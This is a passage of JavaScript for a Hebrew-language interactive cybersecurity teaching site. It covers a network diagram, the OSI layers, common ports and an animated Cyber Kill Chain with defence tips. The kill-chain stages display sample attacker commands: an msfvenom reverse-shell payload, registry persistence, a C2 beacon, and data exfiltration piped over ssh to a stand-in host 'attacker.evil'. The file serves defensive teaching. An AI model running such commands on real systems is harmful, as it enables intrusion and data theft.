/* =======================================================================
   Cyber Mastery Lab — GIGA edition
   כל הלוגיקה: בנאי רשת, OSI, פורטים, שרשרת תקיפה, מפת איומים,
   הגנה לעומק, סימולטור סיכון, קריפטוגרפיה, מסלול, מילון.
   ======================================================================= */
'use strict';

const $ = (sel, root = document) => root.querySelector(sel);
const $$ = (sel, root = document) => Array.from(root.querySelectorAll(sel));
const SVGNS = 'http://www.w3.org/2000/svg';
const svgEl = (tag, attrs = {}) => {
  const el = document.createElementNS(SVGNS, tag);
  for (const k in attrs) el.setAttribute(k, attrs[k]);
  return el;
};
const wait = (ms) => new Promise((r) => setTimeout(r, ms));

/* =======================================================================
   1. רקע מטריקס + רשת הירו
   ======================================================================= */
function initMatrix() {
  const canvas = $('#matrixCanvas');
  const ctx = canvas.getContext('2d');
  const chars = '01ﾊﾐﾋｰｳｼﾅﾓﾆｻﾜﾂｵﾘｱﾎﾃﾏｹabcdef</>{}#$';
  let cols, drops, fontSize;

  function resize() {
    canvas.width = window.innerWidth;
    canvas.height = window.innerHeight;
    fontSize = 14;
    cols = Math.floor(canvas.width / fontSize);
    drops = Array(cols).fill(0).map(() => Math.random() * -50);
  }
  resize();
  window.addEventListener('resize', resize);

  function draw() {
    ctx.fillStyle = 'rgba(5, 8, 19, 0.08)';
    ctx.fillRect(0, 0, canvas.width, canvas.height);
    ctx.fillStyle = 'rgba(79, 224, 200, 0.55)';
    ctx.font = `${fontSize}px monospace`;
    for (let i = 0; i < cols; i++) {
      const ch = chars[(Math.random() * chars.length) | 0];
      ctx.fillText(ch, i * fontSize, drops[i] * fontSize);
      if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) drops[i] = 0;
      drops[i]++;
    }
  }
  setInterval(draw, 60);
}

function initHeroNetwork() {
  const canvas = $('#networkCanvas');
  const ctx = canvas.getContext('2d');
  let nodes = [];

  function resize() {
    const ratio = window.devicePixelRatio || 1;
    canvas.width = canvas.clientWidth * ratio;
    canvas.height = canvas.clientHeight * ratio;
    ctx.setTransform(ratio, 0, 0, ratio, 0, 0);
    const w = canvas.clientWidth;
    const h = canvas.clientHeight;
    nodes = Array.from({ length: 34 }, () => ({
      x: Math.random() * w,
      y: Math.random() * h,
      vx: (Math.random() - 0.5) * 0.4,
      vy: (Math.random() - 0.5) * 0.4,
      r: 1.5 + Math.random() * 2.5,
    }));
  }

  function frame() {
    const w = canvas.clientWidth;
    const h = canvas.clientHeight;
    ctx.clearRect(0, 0, w, h);
    nodes.forEach((n) => {
      n.x += n.vx;
      n.y += n.vy;
      if (n.x < 0 || n.x > w) n.vx *= -1;
      if (n.y < 0 || n.y > h) n.vy *= -1;
    });
    for (let i = 0; i < nodes.length; i++) {
      for (let j = i + 1; j < nodes.length; j++) {
        const d = Math.hypot(nodes[i].x - nodes[j].x, nodes[i].y - nodes[j].y);
        if (d < 120) {
          ctx.strokeStyle = `rgba(124, 139, 255, ${0.18 * (1 - d / 120)})`;
          ctx.lineWidth = 1;
          ctx.beginPath();
          ctx.moveTo(nodes[i].x, nodes[i].y);
          ctx.lineTo(nodes[j].x, nodes[j].y);
          ctx.stroke();
        }
      }
    }
    nodes.forEach((n) => {
      ctx.beginPath();
      ctx.arc(n.x, n.y, n.r, 0, Math.PI * 2);
      ctx.fillStyle = 'rgba(79, 224, 200, 0.9)';
      ctx.fill();
    });
    requestAnimationFrame(frame);
  }
  resize();
  window.addEventListener('resize', resize);
  frame();
}

function initHeroStats() {
  const stats = [
    { end: 7, label: 'שכבות במודל OSI' },
    { end: 12, label: 'מתקפות מוסברות' },
    { end: 65535, label: 'פורטים אפשריים', mono: true },
  ];
  const wrap = $('#heroStats');
  stats.forEach((s) => {
    const el = document.createElement('div');
    el.className = 'hero-stat';
    el.innerHTML = `<b data-end="${s.end}">0</b><span>${s.label}</span>`;
    wrap.appendChild(el);
  });
  const observer = new IntersectionObserver(
    (entries) => {
      entries.forEach((e) => {
        if (!e.isIntersecting) return;
        $$('b[data-end]', wrap).forEach((b) => {
          const end = +b.dataset.end;
          const dur = 1400;
          const start = performance.now();
          const step = (t) => {
            const p = Math.min((t - start) / dur, 1);
            b.textContent = Math.floor(end * (1 - Math.pow(1 - p, 3))).toLocaleString('he-IL');
            if (p < 1) requestAnimationFrame(step);
          };
          requestAnimationFrame(step);
        });
        observer.disconnect();
      });
    },
    { threshold: 0.4 }
  );
  observer.observe(wrap);
}

/* =======================================================================
   2. בנאי הרשת (SVG)
   ======================================================================= */
const netNodes = [
  {
    id: 'internet', icon: '🌐', label: 'האינטרנט', sub: 'WAN', x: 78, y: 230, layer: 'external',
    role: 'הרשת הציבורית שמחוץ לארגון. מכאן מגיעים גם המשתמשים הלגיטימיים וגם התוקפים. אין לנו שליטה על מה שקורה כאן — לכן כל מה שנכנס נחשב "לא אמין" עד שמוכח אחרת.',
    ports: ['0.0.0.0/0', 'BGP', 'DNS'],
    attack: 'התוקף יושב כאן. הוא סורק כתובות IP ציבוריות, מחפש פורטים פתוחים ושירותים חשופים לפני שהוא בכלל נוגע בכם.',
  },
  {
    id: 'firewall', icon: '🧱', label: 'Firewall', sub: 'edge', x: 226, y: 230, layer: 'perimeter',
    role: 'חומת האש היא שומר הסף. היא בודקת כל חבילה מול חוקים (allow/deny) לפי כתובת, פורט ופרוטוקול, וחוסמת תעבורה לא מורשית לפני שהיא נכנסת פנימה.',
    ports: ['inspect all', 'stateful', 'NAT'],
    attack: 'אם חוק שגוי פותח פורט מיותר, או אם מותר "any/any" — התוקף עובר מבלי שנעצור אותו. Firewall מוגדר רשלני שווה דלת פתוחה.',
  },
  {
    id: 'router', icon: '📡', label: 'ראוטר', sub: 'gateway', x: 372, y: 230, layer: 'perimeter',
    role: 'הראוטר מנתב חבילות בין רשתות שונות ומחליט לאן כל חבילה ממשיכה לפי טבלת ניתוב. הוא הגשר בין העולם החיצוני לרשת הפנימית.',
    ports: ['22/SSH admin', 'routing', 'VPN'],
    attack: 'סיסמת ניהול ברירת-מחדל או firmware לא מעודכן הופכים את הראוטר לנקודת השתלטות — מי ששולט בראוטר שולט בכל התעבורה.',
  },
  {
    id: 'switch', icon: '🔀', label: 'סוויץ׳ מרכזי', sub: 'core', x: 512, y: 230, layer: 'internal',
    role: 'הסוויץ׳ מחבר את כל ההתקנים הפנימיים ומעביר תעבורה ביניהם ברמת ה-LAN. חלוקה ל-VLAN-ים כאן היא מה שמפריד בין מחלקות ומגביל תנועה רוחבית.',
    ports: ['VLAN 10/20/30', 'LAN', '802.1Q'],
    attack: 'רשת "שטוחה" בלי הפרדת VLAN מאפשרת לתוקף שחדר למחשב אחד לנוע חופשי (Lateral Movement) לכל שאר המחשבים.',
  },
  {
    id: 'web', icon: '🖥️', label: 'שרת Web', sub: 'DMZ', x: 690, y: 96, layer: 'dmz',
    role: 'שרת ה-Web נמצא ב-DMZ — אזור מבודד שחשוף לאינטרנט אך מופרד מהרשת הפנימית. הוא מגיש את האתר/API ללקוחות.',
    ports: ['80/HTTP', '443/HTTPS'],
    attack: 'זו נקודת המגע הראשונה. חולשות באפליקציה (SQLi, RCE, XSS) הופכות את השרת הזה לדלת הכניסה של התוקף פנימה.',
  },
  {
    id: 'db', icon: '🗄️', label: 'שרת מסד נתונים', sub: 'internal', x: 838, y: 168, layer: 'internal',
    role: 'מסד הנתונים מאחסן את הנכס היקר ביותר: פרטי לקוחות, סיסמאות, כרטיסי אשראי. הוא צריך להיות עמוק ברשת ולא נגיש ישירות מהאינטרנט.',
    ports: ['3306/MySQL', '5432/PostgreSQL'],
    attack: 'היעד הסופי של רוב המתקפות. אם התוקף מגיע לכאן — זו דליפת מידע. הצפנת נתונים וגישה מינימלית הם קו ההגנה האחרון.',
  },
  {
    id: 'emp', icon: '👩‍💻', label: 'עמדת עובד', sub: 'user', x: 690, y: 360, layer: 'internal',
    role: 'מחשב של עובד רגיל. מפעיל דפדפן, מייל ותוכנות עבודה. זו החוליה האנושית — ולכן לרוב הכי חלשה.',
    ports: ['445/SMB', '3389/RDP'],
    attack: 'פישינג, קובץ זדוני או אתר נגוע — לחיצה אחת של העובד נותנת לתוקף דריסת רגל ראשונה בתוך הרשת.',
  },
  {
    id: 'wifi', icon: '📶', label: 'נקודת Wi-Fi', sub: 'access', x: 838, y: 320, layer: 'internal',
    role: 'נקודת גישה אלחוטית שמחברת התקנים ניידים לרשת. נוחה — אך מרחיבה את "שטח התקיפה" אל מעבר לכבלים הפיזיים.',
    ports: ['WPA3', '2.4/5GHz'],
    attack: 'הצפנה חלשה (WEP/WPA2 עם סיסמה קלה) או רשת אורחים לא מבודדת מאפשרות לתוקף מהחניה להתחבר פנימה.',
  },
];

const netLinks = [
  ['internet', 'firewall'],
  ['firewall', 'router'],
  ['router', 'switch'],
  ['switch', 'web'],
  ['switch', 'db'],
  ['switch', 'emp'],
  ['switch', 'wifi'],
  ['web', 'db'],
];

const NET_W = 116;
const NET_H = 64;
const netById = Object.fromEntries(netNodes.map((n) => [n.id, n]));
let netRevealed = false;

function initNetworkBuilder() {
  const linksG = $('#netLinks');
  const nodesG = $('#netNodes');
  const detail = $('#netDetail');

  // links
  netLinks.forEach(([a, b], i) => {
    const na = netById[a];
    const nb = netById[b];
    const path = svgEl('path', {
      class: 'net-link',
      d: `M ${na.x} ${na.y} L ${nb.x} ${nb.y}`,
      'data-i': i,
    });
    linksG.appendChild(path);
  });

  // nodes
  netNodes.forEach((n, i) => {
    const g = svgEl('g', { class: 'node-group', 'data-id': n.id, 'data-i': i });
    g.appendChild(svgEl('rect', {
      class: 'node-box', x: n.x - NET_W / 2, y: n.y - NET_H / 2,
      width: NET_W, height: NET_H, rx: 12,
    }));
    const icon = svgEl('text', { class: 'node-icon', x: n.x, y: n.y - 10 });
    icon.textContent = n.icon;
    g.appendChild(icon);
    const label = svgEl('text', { class: 'node-label', x: n.x, y: n.y + 12 });
    label.textContent = n.label;
    g.appendChild(label);
    const sub = svgEl('text', { class: 'node-sub', x: n.x, y: n.y + 24 });
    sub.textContent = n.sub;
    g.appendChild(sub);
    g.addEventListener('click', () => selectNetNode(n.id));
    nodesG.appendChild(g);
  });

  buildLayerLegend();

  $('#buildBtn').addEventListener('click', buildNetwork);
  $('#resetBuildBtn').addEventListener('click', resetNetwork);
  $('#sendPacketBtn').addEventListener('click', sendPacket);

  function selectNetNode(id) {
    $$('.node-group', nodesG).forEach((g) =>
      g.classList.toggle('selected', g.dataset.id === id)
    );
    const n = netById[id];
    detail.innerHTML = `
      <h4>${n.icon} ${n.label}</h4>
      <div class="detail-chips">${n.ports.map((p) => `<span class="chip">${p}</span>`).join('')}</div>
      <p class="role">${n.role}</p>
      <div class="detail-sec">
        <h6>🛡️ מה התפקיד ברשת</h6>
        <p>${n.role.split('.')[0]}.</p>
      </div>
      <div class="detail-sec attack">
        <h6>💀 איך תוקף מנצל את זה</h6>
        <p>${n.attack}</p>
      </div>`;
  }
  window._selectNetNode = selectNetNode;
}

const LAYER_META = {
  external: { color: '#ff5d6c', label: 'חיצוני / לא אמין' },
  perimeter: { color: '#ffb84d', label: 'היקף (Perimeter)' },
  dmz: { color: '#a479ff', label: 'DMZ' },
  internal: { color: '#4fe0c8', label: 'פנימי (Trusted)' },
};

function buildLayerLegend() {
  const legend = $('#layerLegend');
  legend.innerHTML = Object.values(LAYER_META)
    .map(
      (l) =>
        `<span class="legend-item"><span class="legend-dot" style="background:${l.color}"></span>${l.label}</span>`
    )
    .join('');
}

async function buildNetwork() {
  resetNetwork(false);
  netLog('info', 'מתחיל הרכבת רשת...');
  const links = $$('.net-link');
  const nodes = $$('.node-group');
  const order = ['internet', 'firewall', 'router', 'switch', 'web', 'db', 'emp', 'wifi'];
  for (let i = 0; i < order.length; i++) {
    const g = nodes.find((x) => x.dataset.id === order[i]);
    g.classList.add('revealed');
    const n = netById[order[i]];
    netLog('ok', `+ ${n.label} מחובר (${n.sub})`);
    // reveal links whose both endpoints are revealed
    links.forEach((lk) => {
      const [a, b] = netLinks[+lk.dataset.i];
      const shown = order.slice(0, i + 1);
      if (shown.includes(a) && shown.includes(b)) lk.classList.add('revealed');
    });
    $('#buildProgress').style.width = `${((i + 1) / order.length) * 100}%`;
    await wait(420);
  }
  netRevealed = true;
  netLog('ok', 'הרשת מוכנה. לחצו "שלח חבילת מידע".');
}

function resetNetwork(log = true) {
  $$('.node-group').forEach((g) => g.classList.remove('revealed', 'selected', 'compromised'));
  $$('.net-link').forEach((l) => l.classList.remove('revealed'));
  $('#netPackets').innerHTML = '';
  $('#buildProgress').style.width = '0';
  netRevealed = false;
  if (log) {
    $('#netLog').innerHTML = '<span class="net-log-title">event log</span>';
    netLog('info', 'הרשת אופסה.');
  }
}

function netLog(type, msg) {
  const log = $('#netLog');
  const line = document.createElement('div');
  line.className = type === 'ok' ? 'ok' : type === 'warn' ? 'warn' : type === 'bad' ? 'bad' : '';
  line.textContent = `› ${msg}`;
  log.appendChild(line);
  // keep last ~5 lines visible
  const lines = $$('div', log);
  if (lines.length > 5) lines[0].remove();
}

async function sendPacket() {
  if (!netRevealed) {
    netLog('warn', 'קודם בנו את הרשת (כפתור "בנה").');
    return;
  }
  const chain = ['internet', 'firewall', 'router', 'switch', 'web'];
  const pts = chain.map((id) => netById[id]);
  const d = 'M ' + pts.map((p) => `${p.x} ${p.y}`).join(' L ');
  const path = svgEl('path', { d, fill: 'none', stroke: 'none' });
  $('#netPackets').appendChild(path);
  const total = path.getTotalLength();
  const packet = svgEl('circle', { class: 'net-packet', r: 7 });
  $('#netPackets').appendChild(packet);

  // cumulative length fraction of each node for logging
  const marks = [];
  let acc = 0;
  for (let i = 1; i < pts.length; i++) {
    acc += Math.hypot(pts[i].x - pts[i - 1].x, pts[i].y - pts[i - 1].y);
    marks.push({ frac: acc / total, node: chain[i] });
  }
  const logMsg = {
    firewall: ['ok', 'Firewall: בקשה נבדקה מול חוקים → אושרה'],
    router: ['ok', 'ראוטר: נותב פנימה לפי טבלת ניתוב'],
    switch: ['ok', 'סוויץ׳: הועבר ל-VLAN המתאים'],
    web: ['ok', 'שרת Web: הבקשה התקבלה ונענתה (200 OK)'],
  };
  let fired = 0;
  netLog('info', 'חבילה יוצאת מהאינטרנט →');

  const dur = 2600;
  const start = performance.now();
  return new Promise((resolve) => {
    function step(t) {
      const p = Math.min((t - start) / dur, 1);
      const pt = path.getPointAtLength(p * total);
      packet.setAttribute('cx', pt.x);
      packet.setAttribute('cy', pt.y);
      while (fired < marks.length && p >= marks[fired].frac) {
        const m = logMsg[marks[fired].node];
        if (m) netLog(m[0], m[1]);
        fired++;
      }
      if (p < 1) requestAnimationFrame(step);
      else {
        packet.remove();
        path.remove();
        resolve();
      }
    }
    requestAnimationFrame(step);
  });
}

/* =======================================================================
   3. מודל OSI
   ======================================================================= */
const osiLayers = [
  { n: 7, name: 'Application', he: 'יישום', pdu: 'Data', color: '#4fe0c8',
    fn: 'השכבה שהמשתמש רואה: דפדפן, מייל, אפליקציה. כאן חיים פרוטוקולים כמו HTTP, DNS, SMTP.',
    proto: 'HTTP · HTTPS · DNS · SMTP · FTP',
    attack: 'פישינג, SQL Injection, XSS — רוב המתקפות שהמשתמש נתקל בהן קורות כאן.' },
  { n: 6, name: 'Presentation', he: 'ייצוג', pdu: 'Data', color: '#5ad0e6',
    fn: 'תרגום, קידוד והצפנה של הנתונים לפורמט שהאפליקציה מבינה (למשל TLS, JPEG, ASCII).',
    proto: 'TLS/SSL · JPEG · ASCII',
    attack: 'הצפנה חלשה או תעודות פגומות מאפשרות פענוח תעבורה שאמורה להיות מוגנת.' },
  { n: 5, name: 'Session', he: 'סשן', pdu: 'Data', color: '#6bb8ff',
    fn: 'פתיחה, ניהול וסגירה של "שיחות" בין שני צדדים — שומרת מי מדבר עם מי ומאיזה מצב.',
    proto: 'NetBIOS · RPC · sockets',
    attack: 'חטיפת סשן (Session Hijacking) — גניבת עוגיית התחברות כדי להתחזות למשתמש.' },
  { n: 4, name: 'Transport', he: 'תעבורה', pdu: 'Segment', color: '#7c8bff',
    fn: 'אחראית על אמינות ופיצול לחבילות. TCP מבטיח הגעה מסודרת, UDP מהיר אך "יורה ושוכח".',
    proto: 'TCP · UDP',
    attack: 'SYN Flood ו-סריקות פורטים פועלים בדיוק בשכבה הזו כדי להפיל או למפות שירותים.' },
  { n: 3, name: 'Network', he: 'רשת', pdu: 'Packet', color: '#a479ff',
    fn: 'ניתוב חבילות בין רשתות לפי כתובות IP. כאן עובד הראוטר ומחליט לאן כל חבילה הולכת.',
    proto: 'IP · ICMP · routing',
    attack: 'IP Spoofing וזיוף מסלולי ניתוב מאפשרים להתחזות למקור ולהפנות תעבורה.' },
  { n: 2, name: 'Data Link', he: 'קו נתונים', pdu: 'Frame', color: '#c07dff',
    fn: 'מעבירה נתונים בין התקנים באותה רשת מקומית לפי כתובות MAC. כאן עובד הסוויץ׳.',
    proto: 'Ethernet · MAC · ARP · VLAN',
    attack: 'ARP Spoofing (בסיס למתקפת MITM) ו-MAC flooding מנצלים בדיוק את השכבה הזו.' },
  { n: 1, name: 'Physical', he: 'פיזי', pdu: 'Bits', color: '#ff8fb0',
    fn: 'הביטים עצמם: כבלים, סיבים אופטיים, גלי רדיו, חשמל. פה המידע הופך לאותות פיזיים.',
    proto: 'כבלים · סיבים · Wi-Fi radio',
    attack: 'ניתוק כבל, האזנה פיזית לקו או שיבוש אות רדיו — מתקפות "ידיים על החומרה".' },
];

function initOSI() {
  const stack = $('#osiStack');
  osiLayers.forEach((l) => {
    const row = document.createElement('div');
    row.className = 'osi-layer';
    row.style.setProperty('--layer-color', l.color);
    row.innerHTML = `
      <div class="osi-num" style="background:${l.color}">${l.n}</div>
      <div><strong>${l.name}</strong><small>שכבת ${l.he}</small></div>
      <div class="osi-pdu">${l.pdu}</div>`;
    row.addEventListener('click', () => selectOSI(l.n, row));
    stack.appendChild(row);
  });

  // encapsulation track segments (outer→inner + payload)
  const track = $('#encapTrack');
  const segs = ['Physical', 'Frame', 'Packet', 'Segment', 'DATA', 'Segment', 'Packet', 'Frame', 'Physical'];
  segs.forEach((s) => {
    const el = document.createElement('span');
    el.className = 'encap-seg' + (s === 'DATA' ? ' payload' : '');
    el.textContent = s === 'DATA' ? 'DATA' : `[${s}]`;
    track.appendChild(el);
  });
  $('#encapBtn').addEventListener('click', runEncap);
  selectOSI(7, stack.firstElementChild);
}

function selectOSI(n, row) {
  $$('.osi-layer').forEach((r) => r.classList.remove('active'));
  row.classList.add('active');
  const l = osiLayers.find((x) => x.n === n);
  $('#osiDetail').innerHTML = `
    <h5>שכבה ${l.n} · ${l.name} (${l.he})</h5>
    <p>${l.fn}</p>
    <p><b style="color:${l.color}">פרוטוקולים:</b> ${l.proto}</p>
    <p class="attack-note">💀 <b>וקטור תקיפה:</b> ${l.attack}</p>`;
}

async function runEncap() {
  const segs = $$('.encap-seg');
  segs.forEach((s) => s.classList.remove('on'));
  const mid = 4; // DATA index
  // grow outward from payload
  segs[mid].classList.add('on');
  await wait(350);
  for (let d = 1; d <= mid; d++) {
    segs[mid - d]?.classList.add('on');
    segs[mid + d]?.classList.add('on');
    await wait(300);
  }
}

/* =======================================================================
   4. פורטים ופרוטוקולים
   ======================================================================= */
const ports = [
  { p: 20, proto: 'TCP', svc: 'FTP-Data', risk: 'העברת קבצים לא מוצפנת', open: false },
  { p: 21, proto: 'TCP', svc: 'FTP', risk: 'סיסמאות בטקסט גלוי', open: false },
  { p: 22, proto: 'TCP', svc: 'SSH', risk: 'Brute-force על גישת ניהול', open: true },
  { p: 23, proto: 'TCP', svc: 'Telnet', risk: 'ניהול ללא הצפנה — מסוכן', open: false },
  { p: 25, proto: 'TCP', svc: 'SMTP', risk: 'ממסר דואר פתוח / spam', open: false },
  { p: 53, proto: 'UDP', svc: 'DNS', risk: 'DNS spoofing / tunneling', open: true },
  { p: 80, proto: 'TCP', svc: 'HTTP', risk: 'תעבורה גלויה, חולשות web', open: true },
  { p: 110, proto: 'TCP', svc: 'POP3', risk: 'שליפת מייל לא מוצפנת', open: false },
  { p: 443, proto: 'TCP', svc: 'HTTPS', risk: 'שכבת web — חולשות אפליקציה', open: true },
  { p: 445, proto: 'TCP', svc: 'SMB', risk: 'תולעים ו-Ransomware (EternalBlue)', open: true },
  { p: 3306, proto: 'TCP', svc: 'MySQL', risk: 'מסד נתונים חשוף לאינטרנט', open: false },
  { p: 3389, proto: 'TCP', svc: 'RDP', risk: 'שולחן עבודה מרוחק — יעד מס׳ 1', open: true },
];

function initPorts() {
  const grid = $('#portGrid');
  const tbody = $('#portTable tbody');
  ports.forEach((pt) => {
    const cell = document.createElement('div');
    cell.className = 'port-cell';
    cell.dataset.port = pt.p;
    cell.innerHTML = `<b>${pt.p}</b><small>${pt.svc}</small>`;
    grid.appendChild(cell);

    const tr = document.createElement('tr');
    tr.innerHTML = `<td>${pt.p}/${pt.proto.toLowerCase()}</td><td>${pt.proto}</td><td>${pt.svc}</td><td>${pt.risk}</td>`;
    tbody.appendChild(tr);
  });
  $('#scanBtn').addEventListener('click', runScan);
}

async function runScan() {
  const btn = $('#scanBtn');
  const out = $('#scanOutput');
  btn.disabled = true;
  const cells = $$('.port-cell');
  cells.forEach((c) => c.classList.remove('open', 'closed', 'scanning'));
  out.textContent = '$ nmap -sV 10.0.0.20\nStarting Nmap scan...\n';
  const openList = [];
  for (const cell of cells) {
    cell.classList.add('scanning');
    await wait(140);
    cell.classList.remove('scanning');
    const pt = ports.find((x) => x.p === +cell.dataset.port);
    if (pt.open) {
      cell.classList.add('open');
      openList.push(pt);
      out.textContent += `${pt.p}/${pt.proto.toLowerCase()}  open   ${pt.svc}\n`;
    } else {
      cell.classList.add('closed');
    }
    out.scrollTop = out.scrollHeight;
  }
  out.textContent += `\nנמצאו ${openList.length} פורטים פתוחים. כל אחד מהם = משטח תקיפה פוטנציאלי.\n`;
  out.textContent += `⚠️ שירותי SSH(22), SMB(445), RDP(3389) חשופים — יעדים קלאסיים לתוקף.`;
  out.scrollTop = out.scrollHeight;
  btn.disabled = false;
}

/* =======================================================================
   5. Cyber Kill Chain
   ======================================================================= */
const killChain = [
  {
    icon: '🔭', name: 'Reconnaissance', he: 'איסוף מודיעין',
    hit: [], hot: [], pct: 8,
    term: [
      { t: 'cmd', text: '$ whois target-company.com' },
      { t: 'out', text: 'discovered: 3 public IPs, mail server, VPN portal' },
      { t: 'cmd', text: '$ nmap -sS 203.0.113.10' },
      { t: 'out', text: '22/ssh open · 80/http open · 443/https open' },
    ],
    explain: 'התוקף אוסף מידע פומבי: כתובות IP, עובדים ב-LinkedIn, טכנולוגיות באתר, פורטים פתוחים. עדיין לא נגע בכם — רק מיפה.',
    defense: 'צמצום חשיפת מידע פומבי, הסתרת באנרים של שירותים, ניטור סריקות חריגות.',
  },
  {
    icon: '🧬', name: 'Weaponization', he: 'חימוש',
    hit: [], hot: [], pct: 16,
    term: [
      { t: 'cmd', text: '$ msfvenom -p windows/meterpreter/reverse_tcp -f docx' },
      { t: 'out', text: 'building payload... invoice_2026.docx (macro embedded)' },
      { t: 'good', text: '[+] weaponized document ready' },
    ],
    explain: 'התוקף מכין את ה"נשק": קובץ Word עם מאקרו זדוני, PDF נגוע או לינק מזויף. הכל תפור לפי המידע שאסף בשלב הקודם.',
    defense: 'חסימת מאקרו כברירת מחדל, sandbox לקבצים נכנסים, סינון סוגי קבצים במייל.',
  },
  {
    icon: '📧', name: 'Delivery', he: 'מסירה',
    hit: ['emp'], hot: ['attacker-firewall'], pct: 30,
    term: [
      { t: 'cmd', text: '$ sendmail -t < phish_invoice.eml' },
      { t: 'out', text: 'To: finance@target-company.com' },
      { t: 'out', text: 'Subject: חשבונית לתשלום — דחוף' },
      { t: 'good', text: '[+] email delivered to inbox' },
    ],
    explain: 'הנשק נשלח ליעד — לרוב במייל פישינג משכנע. מספיק שעובד אחד יפתח את הקובץ.',
    defense: 'הדרכות פישינג, סימון מיילים חיצוניים, אימות שולח (SPF/DKIM/DMARC).',
  },
  {
    icon: '💥', name: 'Exploitation', he: 'ניצול חולשה',
    hit: ['emp'], hot: ['attacker-firewall'], pct: 46,
    term: [
      { t: 'out', text: 'user opened invoice_2026.docx' },
      { t: 'out', text: 'macro executing... powershell -enc <base64>' },
      { t: 'bad', text: '[!] exploit triggered on WKSTN-07' },
    ],
    explain: 'העובד פתח את הקובץ, המאקרו רץ וניצל חולשה. הקוד הזדוני מתחיל לפעול על המחשב — דריסת הרגל הראשונה הושגה.',
    defense: 'עדכוני אבטחה שוטפים (Patching), EDR/אנטי-וירוס, הרשאות מוגבלות למשתמש.',
  },
  {
    icon: '🔩', name: 'Installation', he: 'התמקמות',
    hit: ['emp'], hot: [], pct: 60,
    term: [
      { t: 'cmd', text: 'C:\\> reg add ...\\Run /v Updater /d backdoor.exe' },
      { t: 'out', text: 'creating scheduled task "SystemHealth"...' },
      { t: 'bad', text: '[!] persistence established — survives reboot' },
    ],
    explain: 'התוקף מתקין דלת אחורית (backdoor) שתשרוד גם אחרי כיבוי המחשב. עכשיו יש לו אחיזה קבועה.',
    defense: 'ניטור שינויים ב-Registry ומשימות מתוזמנות, application whitelisting.',
  },
  {
    icon: '📡', name: 'Command & Control', he: 'שליטה ובקרה',
    hit: ['emp', 'firewall'], hot: ['attacker-firewall', 'firewall-web'], pct: 78,
    term: [
      { t: 'cmd', text: 'C2> connect attacker.evil:443' },
      { t: 'out', text: 'beacon check-in every 60s (HTTPS, blends in)' },
      { t: 'good', text: '[+] remote shell active on WKSTN-07' },
    ],
    explain: 'המחשב הנגוע "מתקשר הביתה" לשרת השליטה של התוקף דרך תעבורת HTTPS שנראית תמימה. עכשיו התוקף שולט מרחוק.',
    defense: 'ניתוח תעבורה יוצאת חריגה, חסימת דומיינים זדוניים, פרוקסי מנטר.',
  },
  {
    icon: '🎯', name: 'Actions on Objectives', he: 'השגת המטרה',
    hit: ['emp', 'firewall', 'web', 'db'], hot: ['firewall-web', 'web-db'], pct: 100,
    term: [
      { t: 'cmd', text: '$ mysql -h 10.0.0.30 -e "SELECT * FROM customers"' },
      { t: 'out', text: 'dumping 1,240,000 records...' },
      { t: 'cmd', text: '$ tar cz data | ssh exfil@attacker.evil' },
      { t: 'bad', text: '[!] 172MB exfiltrated · breach complete' },
    ],
    explain: 'התוקף נע רוחבית עד מסד הנתונים, אוסף את המידע הרגיש ומוציא אותו החוצה (Exfiltration). זו הפריצה המלאה.',
    defense: 'הצפנת נתונים, הפרדת רשתות (segmentation), DLP וגיבויים מנותקים.',
  },
];

const attackNetNodes = [
  { id: 'attacker', label: 'תוקף', x: 50, y: 160, icon: '💀' },
  { id: 'firewall', label: 'Firewall', x: 160, y: 160, icon: '🧱' },
  { id: 'web', label: 'Web', x: 275, y: 80, icon: '🖥️' },
  { id: 'emp', label: 'עובד', x: 275, y: 240, icon: '👩‍💻' },
  { id: 'db', label: 'DB', x: 385, y: 160, icon: '🗄️' },
];
const attackNetLinks = [
  { id: 'attacker-firewall', a: 'attacker', b: 'firewall' },
  { id: 'firewall-web', a: 'firewall', b: 'web' },
  { id: 'firewall-emp', a: 'firewall', b: 'emp' },
  { id: 'web-db', a: 'web', b: 'db' },
  { id: 'emp-db', a: 'emp', b: 'db' },
];
const anById = Object.fromEntries(attackNetNodes.map((n) => [n.id, n]));
let killTimer = null;
let killIndex = -1;

function initKillChain() {
  const stepsWrap = $('#killSteps');
  killChain.forEach((s, i) => {
    const el = document.createElement('div');
    el.className = 'kill-step';
    el.dataset.i = i;
    el.innerHTML = `<span class="ks-num">0${i + 1}</span><span class="ks-icon">${s.icon}</span><span class="ks-name">${s.he}</span>`;
    el.addEventListener('click', () => {
      stopKill();
      gotoKill(i);
    });
    stepsWrap.appendChild(el);
  });

  // attack net
  const linksG = $('#attackLinks');
  const nodesG = $('#attackNodes');
  attackNetLinks.forEach((lk) => {
    const a = anById[lk.a];
    const b = anById[lk.b];
    linksG.appendChild(
      svgEl('line', { class: 'an-link', 'data-id': lk.id, x1: a.x, y1: a.y, x2: b.x, y2: b.y })
    );
  });
  attackNetNodes.forEach((n) => {
    const g = svgEl('g', { class: 'an-node', 'data-id': n.id });
    g.appendChild(svgEl('rect', { class: 'an-node-box', x: n.x - 34, y: n.y - 26, width: 68, height: 52, rx: 10 }));
    const ic = svgEl('text', { class: 'node-icon', x: n.x, y: n.y - 4, style: 'font-size:18px' });
    ic.textContent = n.icon;
    g.appendChild(ic);
    const lb = svgEl('text', { class: 'an-label', x: n.x, y: n.y + 16 });
    lb.textContent = n.label;
    g.appendChild(lb);
    nodesG.appendChild(g);
  });

  $('#killPlayBtn').addEventListener('click', playKill);
  $('#killResetBtn').addEventListener('click', () => {
    stopKill();
    resetKill();
  });
  resetKill();
}

function resetKill() {
  killIndex = -1;
  $$('.kill-step').forEach((s) => s.classList.remove('active', 'done'));
  $$('.an-node').forEach((n) => n.classList.remove('hit'));
  $$('.an-link').forEach((l) => l.classList.remove('hot'));
  $('#killTerminal').innerHTML = '<span class="out">attacker@kali:~$ </span><span class="term-cursor"></span>';
  $('#killExplain').innerHTML =
    '<h5>מוכן לתקיפה</h5><p>לחצו "הפעל תקיפה" כדי לרוץ אוטומטית דרך 7 השלבים, או לחצו על שלב ספציפי כדי לקפוץ אליו.</p>';
  $('#compromiseFill').style.width = '0';
  $('#compromisePct').textContent = '0%';
}

function gotoKill(i) {
  killIndex = i;
  const stage = killChain[i];
  $$('.kill-step').forEach((s, idx) => {
    s.classList.toggle('active', idx === i);
    s.classList.toggle('done', idx < i);
  });
  // cumulative compromise: apply all hits up to i
  const hitSet = new Set();
  const hotSet = new Set();
  for (let k = 0; k <= i; k++) {
    killChain[k].hit.forEach((h) => hitSet.add(h));
  }
  killChain[i].hot.forEach((h) => hotSet.add(h));
